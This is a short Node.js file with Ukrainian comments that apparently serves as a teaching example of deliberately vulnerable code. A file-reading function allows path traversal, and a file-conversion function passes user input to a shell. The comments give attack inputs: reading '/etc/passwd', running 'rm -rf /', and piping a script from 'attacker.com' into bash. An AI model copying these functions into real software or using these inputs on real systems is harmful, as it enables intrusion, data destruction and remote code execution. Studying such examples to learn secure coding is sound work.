const fs   = require('fs');
const path = require('path');
const { execSync } = require('child_process');

// ВРАЗЛИВІСТЬ 5 — Path Traversal
// Атака: filename = "../../etc/passwd"
// Дозволяє читати будь-який файл на сервері
function readFile(filename) {
  const filePath = './uploads/' + filename;  // немає нормалізації!
  return fs.readFileSync(filePath, 'utf8');
}

// ВРАЗЛИВІСТЬ 6 — Remote Code Execution (RCE) через exec
// Атака: filename = "file.txt; rm -rf /"
// Або:   filename = "file.txt && curl attacker.com/shell.sh | bash"
function convertFile(filename) {
  const cmd = 'convert ./uploads/' + filename + ' ./output/result.png';
  return execSync(cmd);  // пряме виконання shell-команди з user input!
}

module.exports = { readFile, convertFile };